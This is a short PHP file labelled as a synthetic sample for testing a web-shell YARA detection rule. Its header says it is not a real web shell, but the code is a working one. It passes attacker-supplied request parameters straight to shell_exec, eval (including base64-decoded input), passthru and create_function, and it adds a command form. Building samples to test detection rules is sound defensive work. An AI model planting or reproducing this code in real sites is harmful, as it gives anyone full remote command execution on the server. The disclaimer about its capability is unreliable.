<?php
// SYNTHETIC SAMPLE - invented for lab testing only. Not a real web shell.
// Created to exercise the Webshell_Common YARA rule.

if (isset($_POST['cmd'])) {
    $cmd = $_POST['cmd'];
    $out = shell_exec($cmd . ' 2>&1');
    echo "<pre>" . htmlspecialchars($out) . "</pre>";
}

if (isset($_REQUEST['code'])) {
    eval($_REQUEST['code']);
}

if (isset($_GET['p'])) {
    $payload = base64_decode($_GET['p']);
    eval($payload);
}

if (isset($_POST['run'])) {
    passthru($_POST['run']);
}

if (isset($_POST['c'])) {
    $f = create_function('', $_POST['c']);
    $f();
}
?>
<html><body><form method="post"><input name="cmd"><input type="submit"></form></body></html>
